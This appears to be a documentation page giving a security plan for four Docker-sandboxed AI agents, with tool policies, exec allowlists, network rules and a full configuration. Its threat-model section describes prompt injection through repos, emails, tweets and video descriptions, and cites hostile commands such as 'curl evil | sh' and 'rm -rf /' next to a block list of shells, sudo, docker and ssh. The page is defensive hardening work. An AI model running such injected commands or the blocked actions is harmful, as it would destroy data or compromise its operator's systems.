---
title: "Multi-Agent Security Plan: 4-Agent Container Setup"
summary: "Complete security plan for running a coding agent, personal assistant, social digest agent, and financial analyst on a single container host"
read_when: "You want a reference architecture for isolating multiple purpose-built agents with per-agent exec allowlists"
status: active
---

# Multi-Agent Security Plan: 4-Agent Container Setup

This document is a ready-to-deploy security plan for running four purpose-built
agents on a single host, each sandboxed in Docker with least-privilege access.

---

## Agent Overview

```
┌──────────────────────────────────────────────────────────────────────┐
│                     OpenClaw Gateway (Host)                          │
│                                                                      │
│  Routing / Orchestration / Auth / Session Management                 │
│                                                                      │
└──────┬──────────────┬──────────────┬──────────────┬─────────────────┘
       │              │              │              │
  ┌────┴─────┐  ┌─────┴────┐  ┌─────┴────┐  ┌─────┴────┐
  │  Docker  │  │  Docker  │  │  Docker  │  │  Docker  │
  │          │  │          │  │          │  │          │
  │ CODING   │  │ PERSONAL │  │ DIGEST   │  │ FINANCE  │
  │ AGENT    │  │ ASSISTANT│  │ AGENT    │  │ ANALYST  │
  │          │  │          │  │          │  │          │
  │ git, gh  │  │ things   │  │ xcli     │  │ yt-dlp   │
  │ npm, node│  │ gcalcli  │  │ reddit   │  │ discord  │
  │ pnpm, bun│  │ obsidian │  │ curl     │  │ curl     │
  └──────────┘  └──────────┘  └──────────┘  └──────────┘
       │              │              │              │
  ~/projects    ~/assistant    ~/digest      ~/finance
  + obsidian    + obsidian     (isolated)    (isolated)
    (ro)          (rw)
```

---

## Agent Roles and Access Summary

| Agent | Purpose | Exec | Filesystem | Network | Special mounts |
|---|---|---|---|---|---|
| **Coding Agent** | Work on projects, create PRs, run builds/tests | Allowlisted dev CLIs | `~/projects` (rw) | github.com, npmjs.org | Obsidian vault (ro) |
| **Personal Assistant** | Email, tasks, scheduling, notes, productivity | Allowlisted productivity CLIs | `~/assistant-workspace` (rw) | Calendar API, mail API | Obsidian vault (rw) |
| **Digest Agent** | Daily X/Reddit summaries, topic monitoring | Allowlisted social CLIs | `~/digest-workspace` (rw) | twitter.com, reddit.com | None |
| **Financial Analyst** | Stock/finance digest, YouTube/Discord analysis | Allowlisted finance CLIs | `~/finance-workspace` (rw) | youtube.com, discord.com | None |

---

## Security Architecture: Three Layers

Every agent must pass all three layers before any action executes.

### Layer 1: Tool Policy (what tools are available)

Each agent gets only the tool categories it needs. Denied tools cannot be
re-enabled at any lower level.

| Tool | Coding | Assistant | Digest | Finance |
|---|---|---|---|---|
| `read` | yes | yes | yes | yes |
| `write` | yes | yes | yes | yes |
| `edit` | yes | yes | no | no |
| `apply_patch` | yes | no | no | no |
| `exec` | yes | yes | yes | yes |
| `process` | yes | yes | yes | yes |
| `web_search` | yes | yes | yes | yes |
| `web_fetch` | yes | yes | yes | yes |
| `cron` | no | yes | yes | yes |
| `sessions_send` | no | yes | yes | yes |
| `memory_search` | no | yes | yes | yes |
| `memory_get` | no | yes | yes | yes |
| `browser` | **no** | **no** | **no** | **no** |
| `gateway` | **no** | **no** | **no** | **no** |
| `nodes` | **no** | **no** | **no** | **no** |
| `elevated` | **disabled** | **disabled** | **disabled** | **disabled** |

### Layer 2: Sandbox (where tools execute)

All four agents run in Docker containers. No agent runs on the host.

| Setting | Value | Rationale |
|---|---|---|
| `sandbox.mode` | `"all"` | Every session is containerized |
| `sandbox.scope` | `"agent"` | One container per agent (sessions share) |
| `sandbox.backend` | `"docker"` | Docker isolation |
| `fs.workspaceOnly` | `true` | Prevents filesystem escape via path traversal |

Built-in container hardening (automatic, no config needed):
- Non-root user
- Read-only root filesystem
- All Linux capabilities dropped
- Network: `"none"` by default
- Blocked host paths (`/etc`, `/proc`, `/sys`, `/dev`, `/root`, `/boot`, `/run`, Docker socket)
- Seccomp and AppArmor default profiles
- Temp filesystems at `/tmp`, `/var/tmp`, `/run`
- Symlink escape prevention

### Layer 3: Exec Controls (which commands are allowed)

Global exec settings apply to all agents:

| Setting | Value | Purpose |
|---|---|---|
| `exec.host` | `"sandbox"` | Commands run in container, not on host |
| `exec.security` | `"allowlist"` | Only pre-approved command patterns execute |
| `exec.ask` | `"on-miss"` | Prompt operator if command not in allowlist |
| `exec.askFallback` | `"deny"` | If no operator responds, block the command |
| `exec.strictInlineEval` | `true` | Block `python -c`, `node -e`, etc. |

---

## Exec Allowlists

### Shared allowlist (wildcard `"*"` -- merged into every agent)

These are read-only data processing and navigation commands. Safe for all
agents because they cannot modify files, make network connections, or spawn
shells.

```
grep, rg, cat, head, tail, find, ls, echo, jq, sort, uniq, wc, date, cal, mkdir
```

### Per-agent allowlists (unique CLIs only)

| Agent | Allowed commands | Rationale |
|---|---|---|
| **Coding Agent** | `git, gh pr/issue/repo, npm, pnpm, bun, node, tsc, vitest, eslint, cp, mv` | Full dev workflow: version control, package management, build, test, lint |
| **Personal Assistant** | `things-cli, gcalcli` | Task management and calendar -- nothing else |
| **Digest Agent** | `xcli, reddit-cli, curl` | Social platform CLIs + curl for API fetches |
| **Financial Analyst** | `yt-dlp, discord-cli, curl` | YouTube transcript extraction + Discord read + API fetches |

### Permanently blocked (not in any allowlist)

| Command | Why |
|---|---|
| `bash`, `sh`, `zsh` | Arbitrary shell execution -- the #1 injection vector |
| `python`, `node` (non-coding agents) | Arbitrary code execution |
| `rm`, `rmdir` | Destructive operations |
| `chmod`, `chown` | Privilege escalation |
| `sudo`, `su` | Privilege escalation |
| `docker`, `kubectl` | Container/orchestration escape |
| `ssh`, `scp` | Lateral network movement |
| `pip`, `npm` (non-coding agents) | Supply chain injection |
| `wget` | Prefer controlled `curl` only where needed |

---

## Prompt Injection Threat Model

Each agent processes untrusted external content. Here is why injection cannot
escalate in this setup:

### Coding Agent

**Threat surface:** Malicious code in repos, dependency README files, issue
descriptions.

| Defense | Blocks |
|---|---|
| Exec allowlist | Injected `curl evil \| sh` denied -- `sh` not in allowlist |
| `strictInlineEval` | Injected `node -e "..."` blocked even though `node` is allowed |
| Docker sandbox | Even if an allowed command misbehaves, it is in a disposable container |
| No `sessions_send` | Cannot exfiltrate data by messaging other channels |
| Obsidian read-only | Cannot poison your notes |
| No network (default) | Cannot phone home. Enable selectively via Docker network allowlist |

### Personal Assistant

**Threat surface:** Malicious calendar invites, email content, task
descriptions.

| Defense | Blocks |
|---|---|
| Only `things-cli` and `gcalcli` allowed | Injected shell commands have no binary to run them |
| `strictInlineEval` | Even those CLIs cannot be used for eval |
| No `apply_patch` | Cannot modify code or configs |
| Docker sandbox | Blast radius limited to disposable container |
| Workspace isolation | Cannot reach `~/projects` or `~/.ssh` |

### Digest Agent (X and Reddit)

**Threat surface:** Tweets, Reddit posts, comments -- highest injection density.

| Defense | Blocks |
|---|---|
| Only `xcli`, `reddit-cli`, `curl` allowed | A tweet saying `rm -rf /` has no `rm` to call |
| `strictInlineEval` | `curl` cannot be chained into eval |
| No `edit`/`apply_patch` | Cannot modify files beyond its workspace |
| Docker sandbox + no network (default) | Fetched content is processed offline in a sealed container |
| Own isolated workspace | Malicious writes go to `~/digest-workspace`, nowhere else |

### Financial Analyst

**Threat surface:** YouTube video descriptions, Discord messages, financial
data feeds.

| Defense | Blocks |
|---|---|
| Only `yt-dlp`, `discord-cli`, `curl` allowed | Injected commands in video descriptions are inert |
| Discord read-only | Cannot post or modify anything in Discord even if tricked |
| `strictInlineEval` | No eval through any allowed binary |
| Docker sandbox | Sealed container with no host access |
| Own isolated workspace | Completely separated from projects and notes |

---

## Network Policy (Per-Agent)

Default: all containers have `network: "none"`. Enable selectively via
restricted Docker networks with egress filtering.

```
┌────────────────┐     ┌──────────────────────────────────┐
│ Coding Agent   │────→│ github.com, npmjs.org,            │
│                │     │ registry.npmjs.org                │
├────────────────┤     ├──────────────────────────────────┤
│ Personal Asst  │────→│ Google Calendar API, mail API     │
│                │     │ (your specific endpoints only)    │
├────────────────┤     ├──────────────────────────────────┤
│ Digest Agent   │────→│ api.twitter.com, api.reddit.com, │
│                │     │ reddit.com                        │
├────────────────┤     ├──────────────────────────────────┤
│ Finance Agent  │────→│ youtube.com, discord.com          │
│                │     │ (read-only API endpoints)         │
└────────────────┘     └──────────────────────────────────┘

All other egress: BLOCKED
```

Implement via Docker network + proxy or iptables rules on the container
network.

---

## Subagent Restrictions

All agents are limited in what child agents they can spawn:

| Setting | Value |
|---|---|
| `maxSpawnDepth` | `1` (children cannot spawn grandchildren) |
| `maxChildrenPerAgent` | `2` |

Subagents automatically lose access to: `gateway`, `agents_list`,
`session_status`, `cron`, `memory_search`, `memory_get`, `sessions_send`.

This prevents injection from spawning chains of agents to escalate privileges.

---

## Full Configuration

### Main config (`~/.openclaw/config.json`)

```json
{
  "tools": {
    "exec": {
      "host": "sandbox",
      "security": "allowlist",
      "ask": "on-miss",
      "askFallback": "deny",
      "strictInlineEval": true
    },
    "fs": {
      "workspaceOnly": true
    }
  },

  "agents": {
    "defaults": {
      "sandbox": {
        "mode": "all",
        "scope": "agent",
        "backend": "docker",
        "workspaceAccess": "none",
        "docker": {
          "image": "openclaw-sandbox:latest"
        },
        "prune": {
          "idleHours": 24,
          "maxAgeDays": 7
        }
      },
      "subagents": {
        "maxSpawnDepth": 1,
        "maxChildrenPerAgent": 2
      }
    },

    "list": [
      {
        "id": "coding-agent",
        "name": "Coding Agent",
        "workspace": "~/projects",
        "sandbox": {
          "mode": "all",
          "scope": "agent",
          "workspaceAccess": "rw",
          "docker": {
            "image": "openclaw-sandbox-common:latest",
            "binds": [
              { "source": "~/obsidian-vault", "target": "/mnt/obsidian", "readOnly": true }
            ]
          }
        },
        "tools": {
          "profile": "coding",
          "allow": ["read", "write", "edit", "apply_patch", "exec", "process", "web_search", "web_fetch"],
          "deny": ["browser", "gateway", "cron", "nodes", "message", "sessions_send"],
          "elevated": { "enabled": false }
        }
      },

      {
        "id": "personal-assistant",
        "name": "Personal Assistant",
        "workspace": "~/assistant-workspace",
        "sandbox": {
          "mode": "all",
          "scope": "agent",
          "workspaceAccess": "rw",
          "docker": {
            "image": "openclaw-sandbox:latest",
            "binds": [
              { "source": "~/obsidian-vault", "target": "/mnt/obsidian", "readOnly": false }
            ]
          }
        },
        "tools": {
          "profile": "messaging",
          "allow": ["read", "write", "edit", "exec", "process", "web_search", "web_fetch",
                    "sessions_list", "sessions_send", "sessions_history",
                    "memory_search", "memory_get", "cron"],
          "deny": ["apply_patch", "browser", "gateway", "nodes"],
          "elevated": { "enabled": false }
        }
      },

      {
        "id": "digest-agent",
        "name": "X & Reddit Digest",
        "workspace": "~/digest-workspace",
        "sandbox": {
          "mode": "all",
          "scope": "agent",
          "workspaceAccess": "rw",
          "docker": {
            "image": "openclaw-sandbox:latest"
          }
        },
        "tools": {
          "allow": ["read", "write", "exec", "process", "web_search", "web_fetch", "cron",
                    "sessions_send", "memory_search", "memory_get"],
          "deny": ["edit", "apply_patch", "browser", "gateway", "nodes"],
          "elevated": { "enabled": false }
        }
      },

      {
        "id": "finance-analyst",
        "name": "Financial Analyst",
        "workspace": "~/finance-workspace",
        "sandbox": {
          "mode": "all",
          "scope": "agent",
          "workspaceAccess": "rw",
          "docker": {
            "image": "openclaw-sandbox:latest"
          }
        },
        "tools": {
          "allow": ["read", "write", "exec", "process", "web_search", "web_fetch", "cron",
                    "sessions_send", "memory_search", "memory_get"],
          "deny": ["edit", "apply_patch", "browser", "gateway", "nodes"],
          "elevated": { "enabled": false }
        }
      }
    ]
  }
}
```

### Exec approvals (`~/.openclaw/exec-approvals.json`)

```json
{
  "version": 1,
  "defaults": {
    "security": "allowlist",
    "ask": "on-miss",
    "askFallback": "deny"
  },
  "agents": {
    "*": {
      "allowlist": [
        { "pattern": "grep *" },
        { "pattern": "rg *" },
        { "pattern": "cat *" },
        { "pattern": "head *" },
        { "pattern": "tail *" },
        { "pattern": "find *" },
        { "pattern": "ls *" },
        { "pattern": "echo *" },
        { "pattern": "jq *" },
        { "pattern": "sort *" },
        { "pattern": "uniq *" },
        { "pattern": "wc *" },
        { "pattern": "date *" },
        { "pattern": "cal *" },
        { "pattern": "mkdir *" }
      ]
    },
    "coding-agent": {
      "allowlist": [
        { "pattern": "git *" },
        { "pattern": "gh pr *" },
        { "pattern": "gh issue *" },
        { "pattern": "gh repo *" },
        { "pattern": "npm *" },
        { "pattern": "pnpm *" },
        { "pattern": "bun *" },
        { "pattern": "node *" },
        { "pattern": "tsc *" },
        { "pattern": "vitest *" },
        { "pattern": "eslint *" },
        { "pattern": "cp *" },
        { "pattern": "mv *" }
      ]
    },
    "personal-assistant": {
      "allowlist": [
        { "pattern": "things-cli *" },
        { "pattern": "gcalcli *" }
      ]
    },
    "digest-agent": {
      "allowlist": [
        { "pattern": "xcli *" },
        { "pattern": "reddit-cli *" },
        { "pattern": "curl *" }
      ]
    },
    "finance-analyst": {
      "allowlist": [
        { "pattern": "yt-dlp *" },
        { "pattern": "discord-cli *" },
        { "pattern": "curl *" }
      ]
    }
  }
}
```

---

## Pre-Launch Security Checklist

- [ ] Each agent has its own workspace directory (never shared)
- [ ] Each agent has its own `agentDir` (never shared)
- [ ] All agents have `sandbox.mode: "all"`
- [ ] `fs.workspaceOnly: true` is set globally
- [ ] `exec.security: "allowlist"` is set globally
- [ ] `exec.strictInlineEval: true` is set globally
- [ ] `elevated.enabled: false` for all agents
- [ ] Wildcard `"*"` allowlist contains only read-only data commands
- [ ] Per-agent allowlists contain only the specific CLIs each agent needs
- [ ] `bash`, `sh`, `python` (non-coding), `sudo`, `docker` are in NO allowlist
- [ ] Obsidian vault is read-only for coding agent, read-write only for assistant
- [ ] Docker socket is NOT mounted into any container
- [ ] Subagent depth limited to 1
- [ ] Network is `"none"` by default; enabled per-agent via restricted Docker networks
- [ ] Run `openclaw security audit --deep` and resolve all findings
- [ ] Environment variable filtering is active (automatic -- blocks `AWS_*`, `TOKEN_*`, etc.)

---

## See Also

- [Multi-Agent Security and Sandbox Setup Guide](/guides/multi-agent-security-setup) -- full reference for all config options
- [Sandboxing](/gateway/sandboxing) -- sandbox reference
- [Exec Approvals](/tools/exec-approvals) -- allowlist format and resolution
- [Security Audit](/cli/security) -- audit commands
- [Multi-Agent Routing](/concepts/multi-agent) -- agent routing and bindings
